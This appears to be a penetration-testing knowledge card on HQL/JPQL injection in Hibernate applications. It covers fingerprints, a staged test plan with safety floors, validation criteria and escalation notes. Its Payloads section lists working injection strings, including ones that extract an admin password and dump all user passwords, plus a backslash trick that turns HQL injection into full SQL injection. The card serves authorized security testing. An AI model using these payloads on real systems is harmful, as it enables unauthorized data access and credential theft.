# HQL / JPQL Injection (Hibernate)

`pentesting-web/sql-injection/hql-jpql-injection.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/sql-injection/hql-jpql-injection.md)

> Injection into Hibernate HQL/JPQL where classic SQLi fails (no UNION/comments/metadata tables); use quote-balancing, property-error disclosure, subqueries, and a backslash-escape trick to pivot HQL into full SQL injection.

## Fire when you see (fingerprints)
- Java app using Hibernate/JPA (session.createQuery, from Entity where ...)
- String concatenation of input into HQL (e.g. "from Book where title like '%"+input+"%'")
- Hibernate/ORG exception messages or org.hibernate stack traces reaching the client
- Classic SQLi payloads (UNION, --, information_schema) fail but quote-breaking still changes results
- Queries reference entity/property names rather than table/column names


## Test Plan
> Senior-tester execution order for this class. Each case — *trigger* (precondition/observable to confirm first) · *do* (exact action/payload) · *expect* (the signal that means susceptible) · *→* pass/fail routing · floor note where a rung is dangerous. This plan is the executable overlay; the Detection/Exploitation/Payloads sections below are its reference. The card feeds hypotheses — prove on-target and pass the 8-gate before it is a finding.

**P0 · Precondition & trigger-confirm**
- [P0.1] *trigger:* class fires only on a Java Hibernate/JPA sink. *do:* confirm a JVM/Hibernate surface exists — hunt `org.hibernate.*` / `jakarta.persistence` stack traces, `JSESSIONID`, Spring/JSF error pages, `from <Entity> where` grammar. *expect:* a Hibernate/JPA banner or `org.hibernate` exception reaches the client. *→* pass: P1 · fail: **no JVM/Hibernate surface on the target — its stack fingerprints as e.g. PHP, Ruby, Go or Clojure (none using Hibernate/JPA) → class not present, stop.**
- [P0.2] controlled attacker+victim test accounts on the JVM surface if authed; proxy on; capture a clean baseline of the candidate query-bearing request (search / filter / sort param round-trip).

**P1 · Surface mapping**
- [P1.1] enumerate only JVM/Java/Spring surfaces — any Java/Spring service plus any future partner or acquisition API; a non-Hibernate JVM stack (e.g. a Clojure / HoneySQL app) must have its query layer verified before assuming the class, and non-JVM hosts (e.g. a PHP dispatcher) are categorically out.
- [P1.2] on a confirmed Hibernate sink, enumerate params flowing into `createQuery` / `@Query` / Criteria string-concat: free-text search (`title`/`q`/`name` like), order-by / sort fields, filter predicates, anything echoed into an entity-name or property position.

**P2 · Detection probes**
- [P2.1] *trigger:* param reflected into a `like`/`where`. *do:* classic SQLi set (UNION / `--` / `information_schema`) first — expect FAILURE (HQL has none); then quote-break `%' or 1=1 or ''='%` (Payloads). *expect:* result set widens to every entity while classic payloads no-op → HQL, not SQL. *→* pass: P3 · fail: P2.2.
- [P2.2] *do:* reference a non-existent property `%' and DOESNT_EXIST=1 and ''='%` (Payloads). *expect:* Hibernate passes the unknown name through → DB error prints the **generated SQL + every mapped column** (e.g. `contact0_.lastname`). *→* pass: strong confirm + schema leak, P3 · fail: errors suppressed → P2.3.
- [P2.3] *do:* boolean-blind pair — `…like 'A%' … 1=1 …` vs `… 1=2 …` (Payloads row 2). *expect:* deterministic true/false delta (row count / presence). *→* pass: blind oracle, P3 · fail: param not injectable.

**P3 · Confirmation**
- [P3.1] *do:* baseline (benign `title=foo`) vs one-changed-variable (`foo%' or 1=1 or ''='%`), same session/path. *expect:* only the injected variant flips the result set or emits the `org.hibernate`/DB error; benign is clean. *→* pass: injection real, P4.

**P4 · Exploitation ladder**
- [P4.1] *read — cross-entity subquery:* `%' and (select substring(<field>,1,1) from User where username='<your-test-user>')='x' or ''='%` (adapt Payloads). *expect:* boolean oracle returns the known first char of YOUR seeded value → proves arbitrary mapped-entity read. **Floor: point the subquery at a row you own and confirm a value you already know — never pull another user's credential/PII.**
- [P4.2] *error-based value disclosure:* string-vs-number compare (`%11' and (select …)=1 or ''='%`, Payloads) against your own row. *expect:* DB conversion error echoes the value; `group_concat` cast fingerprints the DB. **Floor: one benign marker value only; redact in evidence.**
- [P4.3] *HQL→SQL escape (Hibernate-specific):* backslash trick `test1' AND '1\''=1 UNION SELECT 1,version(),… -- '='1` (Payloads). *expect:* on a backslash-quote-escaping DB the tail becomes real SQL → `version()` renders. **Floor: `version()`/fingerprint only, UNION column count matched to the generated SQL; no exfil beyond mapped entities.**

**P5 · Escalation & chaining**
- [P5.1] limited-HQL → full SQLi (P4.3) only when the generated SQL hits a backslash-escaping dialect — fingerprint the DB via error/`group_concat` first, then a single benign native-function call. Ceiling = demonstrated SQL read, not imagined RCE; not portable across Hibernate versions/dialects.
- [P5.2] pivot to **ORM Injection** (`../orm-injection.md`) when the sink is filter/operator-driven with no string concat; pivot to `hunt-sqli` / SQL injection if a true SQL param surfaces elsewhere on the same JVM service.

**P6 · Validation (8-gate) & evidence**
- [P6.1] capture: benign baseline req/resp, injected req/resp, the single changed variable, the `org.hibernate`/DB error body (redact any real value), the boolean true-vs-false pair, HAR + screenshot. Run the 8-gate. Severity = demonstrated ceiling (schema-leak vs blind-read vs full-SQLi-via-backslash), never the imagined max.

**P7 · Write-back**
- record confirmed / refuted / blocked-by-control + evidence ref to this card's `## Live results` and engagement memory; a clean refutation ("no Hibernate surface in estate") is first-class and stops the next session re-firing.


## Validator

> Discovery ≠ validation (`methodology/VALIDATORS.md`). The finder proposes; a clean-context validator observes this oracle on a replay. The finder never sets `confirmed` or severity.

- **Oracle (signal = real):** against the benign baseline (`title=foo`), the ONE injected variant either (a) reproducibly flips the boolean result set (`…1=1…` vs `…1=2…`, repeated) or (b) emits the Hibernate/DB error printing the generated SQL + mapped columns, or (c) on a backslash-escaping dialect renders a benign native function (`version()`) via the HQL→SQL escape — confirmed against an operator-seeded value you already know (subquery targeting your OWN row), never another user's data.
- **Success shapes:** HQL-layer signal `org.hibernate.*` / `QuerySyntaxException` / the generated-SQL echo with mapped column names (e.g. `contact0_.lastname`) from a non-existent-property probe (`%' and DOESNT_EXIST=1 and ''='%`); per-DBMS error fingerprint inside the generated SQL — MySQL `error in your SQL syntax`/`group_concat`, Postgres `PG::…`/`string_agg`, MSSQL `Incorrect syntax near`, Oracle `ORA-`, SQLite; boolean-blind row-count/presence delta; `version()` rendering only on a `\`-quote-escaping dialect via the backslash trick. HQL has no UNION/comments/sleep in the HQL layer — absence of a classic in-band or timing-sleep shape is NOT a negative; the boolean delta + error disclosure confirm.
- **Benign proof (floor):** point every subquery at a row YOU seeded and confirm a value you already know; one benign marker value (redact in evidence); any UNION renders only `version()`/fingerprint with the column count matched to the generated SQL; never pull another user's credential/PII.
- **Severity:** set by the oracle from demonstrated reach via `methodology/SEVERITY-RUBRIC.md` (precondition recorded separately from impact). Anchor: High — a proven data path (planted-sentinel / own-row read, or HQL→SQL UNION reaching real SQL beyond mapped entities); Critical only if the injection reaches auth bypass or RCE; boolean/error-disclosure only, no data path = Medium.
- **Fallback:** clean deterministic oracle.

**Dedup:** per-input · key = host + the injectable param/sink (`createQuery`/`@Query`/Criteria string-concat position) — each injectable sink is its own fix (`methodology/FINDING-LIFECYCLE.md §4`)


## Detection
- Break out with a trailing ''=' to absorb the app's closing quote and keep HQL valid
- Reference a non-existent property (%' and DOESNT_EXIST=1 and ''='%) — Hibernate passes unknown names to SQL, so the DB error prints the whole generated SQL and all mapped columns
- Boolean-blind confirmation of a hidden property via like comparison


## Exploitation
- Quote-balancing without comments: %' or 1=1 or ''='% returns every entity
- Boolean-blind brute force of hidden properties: %' and promoCode like 'A%' or 1=2 and ''='%
- Cross-entity read via subquery (joins limited to mapped relationships, subqueries reach any mapped entity): substring extraction from User where username='admin'
- Error-based value disclosure: compare a string column to a number to trigger a DB conversion error that leaks the value; unknown functions like group_concat() pass through to SQL to dump many rows per error / fingerprint the DB


## Escalation
- HQL->SQL escape: the HQL lexer treats \ as ordinary and escapes quotes by doubling, but a DB that treats \ as a quote-escape parses the literal differently, letting everything after become real SQL with UNION/comments/native functions available
- Limited HQL injection -> full SQL injection (data exfil beyond mapped entities) when generated SQL hits a backslash-escaping DB


## Bypasses
- Works despite HQL having no UNION, no comments, no metadata tables, and only a subset of DBMS functions
- ''=' absorbs the application-appended closing quote in place of a SQL comment


## Payloads
```
%' or 1=1 or ''='%
%' and promoCode like 'A%' or 1=2 and ''='%
%' and DOESNT_EXIST=1 and ''='%
%' and (select substring(password,1,1) from User where username='admin') = 'a' or ''='%
%11' and (select password from User where username='admin')=1 or ''='%
%11' and (select cast(group_concat(password) as string) from User)=1 or ''='%
test1' AND '1\''=1 UNION SELECT 1,version(),3,4,5,6 -- '='1
```


## Notes
- Backslash HQL->SQL trick is Hibernate-specific, not a JPQL guarantee; not portable across Hibernate versions or SQL dialects
- Match UNION column count to the SQL Hibernate actually generates
- For ORM filter/operator abuse without string concatenation, see ORM Injection


## Related
- ../orm-injection.md
- hunt-sqli
- SQL injection
